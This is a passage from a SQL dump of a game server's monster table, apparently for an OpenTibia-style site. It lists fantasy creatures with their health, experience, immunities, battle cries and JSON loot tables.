(13126, 0, 'Yeti', 0, 160000, 400000, 190, 0, '[\"Hisss!\"]', '[\"lifedrain\",\"paralyze\",\"outfit\",\"drunk\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"50\",\"chance\":\"65000\"},{\"id\":\"8888;2500;2472;8885;8884\",\"count\":1,\"chance\":\"600\"},{\"id\":\"3983;2495;2469;7894\",\"count\":1,\"chance\":\"500\"},{\"id\":\"5462;2644;11118;11240\",\"count\":1,\"chance\":\"1200\"},{\"id\":\"2537;2514;2499\",\"count\":1,\"chance\":\"710\"},{\"id\":\"40407\",\"count\":1,\"chance\":\"300\"}]', NULL),
(13127, 0, 'Ice Witch', 0, 160000, 400000, 190, 0, '[\"Whirr!\"]', '[\"lifedrain\",\"paralyze\",\"outfit\",\"drunk\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"50\",\"chance\":\"65000\"},{\"id\":\"8888;2500;2472;8885;8884\",\"count\":1,\"chance\":\"600\"},{\"id\":\"3983;2495;2469;7894\",\"count\":1,\"chance\":\"500\"},{\"id\":\"5462;2644;11118;11240\",\"count\":1,\"chance\":\"1200\"},{\"id\":\"2537;2514;2499\",\"count\":1,\"chance\":\"710\"},{\"id\":\"40407\",\"count\":1,\"chance\":\"300\"}]', NULL),
(13128, 0, 'Ice Dragon', 0, 160000, 500000, 240, 0, '[\"Hiss.\",\"Zap! Zap!\"]', '[\"paralyze\",\"outfit\",\"drunk\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"50\",\"chance\":\"65000\"},{\"id\":\"8888;2500;2472;8885;8884\",\"count\":1,\"chance\":\"600\"},{\"id\":\"3983;2495;2469;7894\",\"count\":1,\"chance\":\"500\"},{\"id\":\"5462;2644;11118;11240\",\"count\":1,\"chance\":\"1200\"},{\"id\":\"2537;2514;2499\",\"count\":1,\"chance\":\"710\"},{\"id\":\"40407\",\"count\":1,\"chance\":\"300\"}]', NULL),
(13129, 0, 'Elite Ice Dragon', 0, 160000, 1000000, 240, 0, '[\"Hiss.\",\"Zap! Zap!\"]', '[]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"50\",\"chance\":\"65000\"},{\"id\":\"8888;2500;2472;8885;8884\",\"count\":1,\"chance\":\"600\"},{\"id\":\"3983;2495;2469;7894\",\"count\":1,\"chance\":\"500\"},{\"id\":\"5462;2644;11118;11240\",\"count\":1,\"chance\":\"1200\"},{\"id\":\"2537;2514;2499\",\"count\":1,\"chance\":\"710\"},{\"id\":\"40407\",\"count\":1,\"chance\":\"300\"}]', NULL),
(13130, 0, 'Elite Ice Witch', 0, 160000, 1000000, 240, 0, '[\"Whirr!\"]', '[\"lifedrain\",\"paralyze\",\"outfit\",\"drunk\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"50\",\"chance\":\"65000\"},{\"id\":\"8888;2500;2472;8885;8884\",\"count\":1,\"chance\":\"600\"},{\"id\":\"3983;2495;2469;7894\",\"count\":1,\"chance\":\"500\"},{\"id\":\"5462;2644;11118;11240\",\"count\":1,\"chance\":\"1200\"},{\"id\":\"2537;2514;2499\",\"count\":1,\"chance\":\"710\"},{\"id\":\"40407\",\"count\":1,\"chance\":\"300\"}]', NULL),
(13131, 0, 'Elite Yeti', 0, 160000, 1000000, 240, 0, '[\"Hisss!\"]', '[\"lifedrain\",\"paralyze\",\"outfit\",\"drunk\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"50\",\"chance\":\"65000\"},{\"id\":\"8888;2500;2472;8885;8884\",\"count\":1,\"chance\":\"600\"},{\"id\":\"3983;2495;2469;7894\",\"count\":1,\"chance\":\"500\"},{\"id\":\"5462;2644;11118;11240\",\"count\":1,\"chance\":\"1200\"},{\"id\":\"2537;2514;2499\",\"count\":1,\"chance\":\"710\"},{\"id\":\"40407\",\"count\":1,\"chance\":\"300\"}]', NULL),
(13132, 0, 'Saga', 0, 80000000, 45000000, 165, 0, '[]', '[\"paralyze\",\"outfit\",\"drunk\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'venom', '[]', NULL),
(13133, 0, 'Orc Leader', 640, 3000, 18000, 90, 0, '[\"Ulderek futgyr human!\"]', '[]', NULL, 1, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"50\",\"chance\":\"15000\"},{\"id\":\"2666\",\"count\":\"2\",\"chance\":\"9000\"},{\"id\":\"2497\",\"count\":1,\"chance\":\"1300\"},{\"id\":\"2529\",\"count\":1,\"chance\":\"1100\"},{\"id\":\"2477;7895\",\"count\":1,\"chance\":\"1000\"}]', NULL),
(13134, 0, 'Orc Warlord', 0, 4000, 20000, 90, 0, '[\"Ranat Ulderek!\",\"Orc buta bana!\",\"Ikem rambo zambo!\",\"Futchi maruk buta!\"]', '[\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"50\",\"chance\":\"15000\"},{\"id\":\"2666\",\"count\":\"2\",\"chance\":\"9000\"},{\"id\":\"2497\",\"count\":1,\"chance\":\"1300\"},{\"id\":\"2529\",\"count\":1,\"chance\":\"1100\"},{\"id\":\"2477;7895\",\"count\":1,\"chance\":\"1000\"}]', NULL),
(13135, 0, 'Orc Rider', 490, 2500, 18000, 90, 1, '[\"Grrrrrrr\",\"Orc arga Huummmak!\"]', '[]', NULL, 0, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"50\",\"chance\":\"15000\"},{\"id\":\"2666\",\"count\":\"2\",\"chance\":\"9000\"},{\"id\":\"2497\",\"count\":1,\"chance\":\"1300\"},{\"id\":\"2529\",\"count\":1,\"chance\":\"1100\"},{\"id\":\"2477;7895\",\"count\":1,\"chance\":\"1000\"}]', NULL),
(13136, 0, 'Orcaruz', 0, 60000, 160000, 90, 1, '[]', '[\"paralyze\",\"earth\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2160\",\"count\":\"30\",\"chance\":\"66000\"},{\"id\":\"2666\",\"count\":\"2\",\"chance\":\"11111\"},{\"id\":\"40407\",\"count\":\"2\",\"chance\":\"20000\"},{\"id\":\"2497\",\"count\":1,\"chance\":\"1300\"},{\"id\":\"2529\",\"count\":1,\"chance\":\"1100\"},{\"id\":\"2477;7895\",\"count\":1,\"chance\":\"1000\"}]', NULL),
(13137, 0, 'Snorlax', 300, 85000, 200000, 115, 0, '[\"Nothing is stronger than my pure hatred!\",\"Mors Certa, Hora Certa.\",\"My rancour will devour you.\"]', '[\"lifedrain\",\"outfit\",\"paralyze\",\"drunk\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2160\",\"count\":\"10\",\"chance\":\"10000\"},{\"id\":\"2152\",\"count\":\"100\",\"chance\":\"43525\"}]', NULL),
(13138, 0, 'Fire Man', 0, 30500, 35500, 215, 0, '[\"Hot, eh?\",\"Hell, oh hell!\"]', '[\"lifedrain\",\"paralyze\",\"outfit\",\"drunk\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'fire', '[{\"id\":\"2152\",\"count\":\"5\",\"chance\":\"25000\"},{\"id\":\"2492\",\"count\":1,\"chance\":\"1000\"},{\"id\":\"2520\",\"count\":1,\"chance\":\"500\"}]', NULL),
(13139, 0, 'Giant Asura', 0, 50000, 185000, 105, 0, '[]', '[\"invisible\",\"paralyze\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"25\",\"chance\":\"65000\"},{\"id\":\"5741;2645\",\"count\":1,\"chance\":\"1200\"},{\"id\":\"11302;11301;11304;11303\",\"count\":1,\"chance\":\"600\"},{\"id\":\"8891;9931;11356\",\"count\":1,\"chance\":\"1200\"},{\"id\":\"2522;2520;11117\",\"count\":1,\"chance\":\"500\"},{\"id\":\"8889;8887;12607\",\"count\":1,\"chance\":\"710\"},{\"id\":\"40407\",\"count\":1,\"chance\":\"100\"}]', NULL),
(13140, 0, 'Death Dragon', 0, 120000, 800000, 115, 0, '[\"FEEEED MY ETERNAL HUNGER!\",\"I SENSE LIFE\"]', '[\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'undead', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43750\"},{\"id\":\"11233\",\"count\":1,\"chance\":\"5000\"},{\"id\":\"2152\",\"count\":\"25\",\"chance\":\"65000\"},{\"id\":\"5741;2645\",\"count\":1,\"chance\":\"6000\"},{\"id\":\"11302;11301;11304;11303\",\"count\":1,\"chance\":\"5000\"},{\"id\":\"8891;9931;11356\",\"count\":1,\"chance\":\"8000\"},{\"id\":\"2522;2520;11117\",\"count\":1,\"chance\":\"9000\"},{\"id\":\"8889;8887;12607;8880\",\"count\":1,\"chance\":\"4200\"},{\"id\":\"40407\",\"count\":1,\"chance\":\"200\"}]', NULL),
(13141, 0, 'Evil Man', 0, 250000, 1000000, 115, 1, '[\"Death!\",\"Come a little closer!\",\"The end is near!\"]', '[\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'undead', '[{\"id\":\"2157\",\"count\":\"6\",\"chance\":\"30000\"},{\"id\":\"2666\",\"count\":\"2\",\"chance\":\"11111\"},{\"id\":\"40407\",\"count\":\"2\",\"chance\":\"4000\"}]', NULL),
(13142, 0, 'Apocalypse', 0, 160000, 155000, 115, 1, '[\"BOW TO THE POWER OF THE RUTHLESS SEVEN!\",\"DESTRUCTION!\",\"CHAOS!\",\"DEATH TO ALL!\"]', '[\"fire\",\"poison\",\"lifedrain\",\"paralyze\",\"outfit\",\"drunk\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'fire', '[{\"id\":\"2152\",\"count\":\"10\",\"chance\":\"25000\"},{\"id\":\"2470\",\"count\":1,\"chance\":\"1000\"},{\"id\":\"2514\",\"count\":1,\"chance\":\"500\"}]', NULL),
(13143, 0, 'Morgaroth', 0, 160000, 150000, 115, 1, '[\"I AM MORGAROTH, LORD OF THE TRIANGLE ... AND YOU ARE LOST!\",\"THE TRIANGLE OF TERROR WILL RISE!\",\"MY SEED IS FEAR AND MY HARVEST ARE YOUR SOULS!\",\"ZATHROTH! LOOK AT THE DESTRUCTION I AM CAUSING IN YOUR NAME!\"]', '[\"fire\",\"poison\",\"lifedrain\",\"paralyze\",\"outfit\",\"drunk\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'fire', '[{\"id\":\"2152\",\"count\":\"10\",\"chance\":\"25000\"},{\"id\":\"2470\",\"count\":\"1\",\"chance\":\"1000\"},{\"id\":\"5943\",\"count\":\"1\",\"chance\":\"5000\"},{\"id\":\"2514\",\"count\":\"1\",\"chance\":\"500\"}]', NULL),
(13144, 0, 'Massacre', 0, 20000000, 30000000, 240, 0, '[]', '[\"lifedrain\",\"paralyze\",\"outfit\",\"drunk\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[]', NULL),
(13145, 0, 'Draken Spellweaver', 0, 155000, 1000000, 215, 0, '[\"Kazzzzuuuum!!\",\"Fissziss!\",\"Zzzzzooom!!\"]', '[\"lifedrain\",\"paralyze\",\"outfit\",\"drunk\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":2148,\"count\":\"100\",\"chance\":\"50000\"},{\"id\":2148,\"count\":\"100\",\"chance\":\"50000\"},{\"id\":2152,\"count\":\"5\",\"chance\":\"25030\"}]', NULL),
(13146, 0, 'Elite Draken Spellweaver', 0, 155000, 2000000, 215, 0, '[\"Kazzzzuuuum!!\",\"Fissziss!\",\"Zzzzzooom!!\"]', '[\"lifedrain\",\"paralyze\",\"outfit\",\"drunk\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":2148,\"count\":\"100\",\"chance\":\"50000\"},{\"id\":2148,\"count\":\"100\",\"chance\":\"50000\"},{\"id\":2152,\"count\":\"5\",\"chance\":\"25030\"}]', NULL),
(13147, 0, 'Freegoiz', 0, 5000000, 300000000, 340, 1, '[\"BOW TO THE POWER OF THE RUTHLESS SEVEN!\",\"DESTRUCTION!\",\"CHAOS!\",\"DEATH TO ALL!\"]', '[\"lifedrain\",\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'fire', '[]', NULL),
(13148, 0, 'Tarrasque', 0, 155000, 2000000, 215, 0, '[\"GGRRRRR!\",\"ZZZZZZSSS!\"]', '[\"lifedrain\",\"paralyze\",\"outfit\",\"drunk\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"41409\",\"count\":\"1\",\"chance\":\"7000\"}]', NULL),
(13149, 0, 'Talath', 0, 600000000, 510000000, 290, 0, '[]', '[\"lifedrain\",\"paralyze\",\"outfit\",\"drunk\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'undead', '[]', NULL),
(13150, 0, 'Gloomfire', 0, 600000000, 510000000, 290, 0, '[\"GGRRRRR!\",\"ZZZZZZSSS!\"]', '[\"lifedrain\",\"paralyze\",\"outfit\",\"drunk\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"45706\",\"count\":\"1\",\"chance\":\"10000\"},{\"id\":\"41402\",\"count\":\"1\",\"chance\":\"100000\"}]', NULL),
(13151, 0, 'Vorathrax', 0, 155000, 3000000, 215, 0, '[\"GGRRRRR!\",\"ZZZZZZSSS!\"]', '[\"lifedrain\",\"paralyze\",\"outfit\",\"drunk\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"45706\",\"count\":\"1\",\"chance\":\"50\"},{\"id\":\"38977;38983\",\"count\":\"1\",\"chance\":\"35000\"}]', NULL),
(13152, 0, 'Plant', 0, 0, 55000, 1, 0, '[]', '[\"physical\",\"energy\",\"fire\",\"poison\",\"ice\",\"holy\",\"death\",\"lifedrain\",\"paralyze\",\"outfit\",\"drunk\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'venom', '[]', NULL),
(13153, 0, 'Dwarf', 0, 30000, 500000, 290, 0, '[]', '[\"paralyze\",\"invisible\"]', NULL, 1, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"25\",\"chance\":\"65000\"}]', NULL),
(13154, 0, 'Dwarf Geomancer', 0, 12000, 8000000, 125, 0, '[\"Hail Durin!\",\"Earth is the strongest element.\",\"Dust to dust.\"]', '[\"drown\",\"paralyze\",\"invisible\",\"earth\",\"drunk\",\"outfit\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[]', NULL),
(13155, 0, 'Infernal Demon', 0, 155000, 4000000, 215, 0, '[\"The smell of fear follows you.\",\"Your soul will burn.\"]', '[\"lifedrain\",\"paralyze\",\"outfit\",\"drunk\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2152\",\"count\":\"50\",\"chance\":\"25000\"}]', NULL),
(13156, 0, 'Mitmah Vanguard', 0, 300000000, 710000000, 290, 0, '[]', '[\"lifedrain\",\"paralyze\",\"outfit\",\"drunk\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'venom', '[]', NULL),
(13157, 0, 'The Archer', 530, 1000, 8000000, 1, 0, '[\"Guess who we\'re hunting, haha!\",\"Guess who we are hunting!\",\"Bullseye!\",\"You\'ll make a nice trophy!\"]', '[]', NULL, 0, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[]', NULL),
(13158, 0, 'Preceptor Lazare', 0, 155000, 3000000, 215, 0, '[\"GGRRRRR!\",\"ZZZZZZSSS!\"]', '[\"lifedrain\",\"paralyze\",\"outfit\",\"drunk\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'undead', '[]', NULL),
(13159, 0, 'Incendrax', 0, 500000000, 910000000, 290, 0, '[]', '[\"lifedrain\",\"paralyze\",\"outfit\",\"drunk\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'venom', '[{\"id\":\"12648\",\"count\":\"1\",\"chance\":\"100000\"}]', NULL),
(13160, 0, 'Terramite', 0, 155000, 3000000, 365, 0, '[\"GGRRRRR!\",\"ZZZZZZSSS!\"]', '[\"lifedrain\",\"paralyze\",\"outfit\",\"drunk\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'undead', '[]', NULL),
(13161, 0, 'Ormathulak', 0, 500000000, 910000000, 290, 1, '[]', '[\"lifedrain\",\"paralyze\",\"outfit\",\"drunk\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'venom', '[]', NULL),
(13162, 0, 'Dead Lord', 0, 500000000, 910000000, 290, 1, '[]', '[\"lifedrain\",\"paralyze\",\"outfit\",\"drunk\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'venom', '[]', NULL),
(13163, 0, 'Rexxar', 0, 110000000, 50000000, 290, 0, '[]', '[\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[]', NULL),
(13164, 0, 'Pyro Sludge', 0, 400000, 800000, 315, 1, '[\"Death!\",\"Come a little closer!\",\"The end is near!\"]', '[\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[]', NULL),
(13165, 0, 'Zaoan Badger', 305, 70, 65, 1, 0, '[]', '[]', NULL, 0, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"70\",\"chance\":\"37500\"},{\"id\":\"2148\",\"count\":\"50\",\"chance\":\"37500\"},{\"id\":\"7461;3968;7896;11303;2527\",\"count\":\"1\",\"chance\":\"1000\"},{\"id\":\"25379\",\"count\":\"1\",\"chance\":\"50\"}]', NULL),
(13166, 0, 'Nightdweller', 0, 2000000, 18000000, 280, 0, '[]', '[\"invisible\",\"paralyze\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[]', NULL),
(13167, 0, 'Trainer', 0, 0, 99990000, 1, 0, '[]', '[\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"20\",\"chance\":\"100000\"},{\"id\":\"1949\",\"count\":1,\"chance\":\"10000\"},{\"id\":\"2467\",\"count\":1,\"chance\":\"10000\"},{\"id\":\"2642\",\"count\":1,\"chance\":\"6666\"},{\"id\":\"1987\",\"count\":1,\"chance\":\"100000\"},{\"id\":\"2044\",\"count\":1,\"chance\":\"6666\"},{\"id\":\"2689\",\"count\":\"3\",\"chance\":\"20000\"},{\"id\":\"2401\",\"count\":1,\"chance\":\"3333\"},{\"id\":\"2166\",\"count\":1,\"chance\":\"1428\"}]', NULL),
(13168, 0, 'Kongra', 0, 35000, 3500, 45, 0, '[\"Hugah!\",\"Ungh! Ungh!\",\"Huaauaauaauaa!\"]', '[]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"5883\",\"count\":\"1\",\"chance\":\"5000\"}]', NULL),
(13169, 0, 'Merklin', 0, 35000, 3500, 45, 0, '[\"Ugh! Ugh! Ugh!\",\"Holy banana!\",\"Chakka! Chakka!\"]', '[]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"5883\",\"count\":\"1\",\"chance\":\"5000\"}]', NULL),
(13170, 0, 'Sibang', 0, 35000, 3500, 45, 0, '[\"Eeeeek! Eeeeek\",\"Huh! Huh! Huh!\",\"Ahhuuaaa!\"]', '[]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"5883\",\"count\":\"1\",\"chance\":\"5000\"}]', NULL),
(13171, 0, 'King Kong', 0, 30000, 45000, 70, 0, '[\"Hugah!\",\"Ungh! Ungh!\",\"Huaauaauaauaa!\"]', '[]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2160\",\"count\":\"15\",\"chance\":\"45412\"},{\"id\":\"40407\",\"count\":\"2\",\"chance\":\"3000\"},{\"id\":\"13247\",\"count\":1,\"chance\":\"5000\"},{\"id\":\"25376\",\"count\":\"2\",\"chance\":\"2000\"},{\"id\":\"41048\",\"count\":1,\"chance\":\"2000\"},{\"id\":\"5883\",\"count\":\"3\",\"chance\":\"10000\"},{\"id\":\"25380\",\"count\":1,\"chance\":\"2000\"}]', NULL),
(13172, 0, 'Desert Amazon', 0, 75000, 13000, 150, 0, '[]', '[]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[]', NULL),
(13173, 0, 'Desert Slime', 0, 75000, 13000, 150, 0, '[]', '[]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'undead', '[]', NULL),
(13174, 0, 'Elementalist', 0, 75000, 13000, 150, 0, '[]', '[]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[]', NULL),
(13175, 0, 'Desert Boss', 0, 160875, 160000, 80, 0, '[\"So you think you are cool?\",\"I hope it is not too cold for you! HeHeHe.\",\"Freeze!\"]', '[]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2160\",\"count\":\"5\",\"chance\":\"45412\"},{\"id\":\"40407\",\"count\":\"2\",\"chance\":\"3000\"},{\"id\":\"13508\",\"count\":\"1\",\"chance\":\"5000\"},{\"id\":\"2129\",\"count\":\"1\",\"chance\":\"5000\"},{\"id\":\"25376\",\"count\":\"1\",\"chance\":\"2000\"},{\"id\":\"41048\",\"count\":\"1\",\"chance\":\"2000\"},{\"id\":\"25380\",\"count\":\"1\",\"chance\":\"2000\"}]', NULL),
(13176, 0, 'Vampire Bride', 0, 150000, 45000, 115, 0, '[\"Kneel before your Mistress!\",\"Dead is the new alive.\",\"Come, let me kiss you, darling. Oh wait, I meant kill.\",\"Enjoy the pain - I know you love it.\"]', '[]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[]', NULL),
(13177, 0, 'Vampire', 0, 150000, 45000, 115, 1, '[\"BLOOD!\",\"Let me kiss your neck.\",\"I smell warm blood.\",\"I call you, my bats! Come!\"]', '[]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[]', NULL);
INSERT INTO `myaac_monsters` (`id`, `hidden`, `name`, `mana`, `exp`, `health`, `speed_lvl`, `use_haste`, `voices`, `immunities`, `elements`, `summonable`, `convinceable`, `pushable`, `canpushitems`, `canwalkonenergy`, `canwalkonpoison`, `canwalkonfire`, `runonhealth`, `hostile`, `attackable`, `rewardboss`, `defense`, `armor`, `canpushcreatures`, `race`, `loot`, `summons`) VALUES
(13178, 0, 'Crypt Shambler', 0, 150000, 45000, 100, 0, '[\"Uhhhhhhh!\",\"Aaaaahhhh!\",\"Hoooohhh!\",\"Chhhhhhh!\"]', '[]', NULL, 0, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'undead', '[]', NULL),
(13179, 0, 'Verminor', 0, 190000, 400000, 115, 1, '[\"I AM verminor, LORD OF THIS WORLD ... AND YOU DARE FACE ME?!\",\"THE TRIANGLE OF TERROR WILL RISE!\",\"MY SEED IS FEAR AND MY HARVEST ARE YOUR SOULS!\",\"COME MY MINIONS ... LET US TEAR THIS WORLD APART!\"]', '[]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'fire', '[{\"id\":\"2160\",\"count\":\"70\",\"chance\":\"35000\"},{\"id\":\"2157\",\"count\":\"2\",\"chance\":\"4000\"},{\"id\":\"40407\",\"count\":\"3\",\"chance\":\"3000\"},{\"id\":\"18447\",\"count\":\"1\",\"chance\":\"7000\"},{\"id\":\"25376\",\"count\":\"2\",\"chance\":\"2000\"},{\"id\":\"41120\",\"count\":\"1\",\"chance\":\"5000\"},{\"id\":\"41048\",\"count\":\"1\",\"chance\":\"3000\"},{\"id\":\"42422\",\"count\":\"1\",\"chance\":\"250\"},{\"id\":\"25380\",\"count\":\"1\",\"chance\":\"2500\"}]', NULL),
(13180, 0, 'Cocooned Crypt', 0, 300000, 70000, 115, 0, '[\"Kneel before your Mistress!\",\"Dead is the new alive.\"]', '[]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[]', NULL),
(13181, 0, 'Silken Depths', 0, 300000, 70000, 100, 0, '[\"Aaaaahhhh!\"]', '[]', NULL, 0, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'undead', '[]', NULL),
(13182, 0, 'The Tangled Pit', 0, 300000, 400000, 115, 1, '[\"I AM verminor, LORD OF THIS WORLD ... AND YOU DARE FACE ME?!\",\"THE TRIANGLE OF TERROR WILL RISE!\",\"MY SEED IS FEAR AND MY HARVEST ARE YOUR SOULS!\",\"COME MY MINIONS ... LET US TEAR THIS WORLD APART!\"]', '[]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', 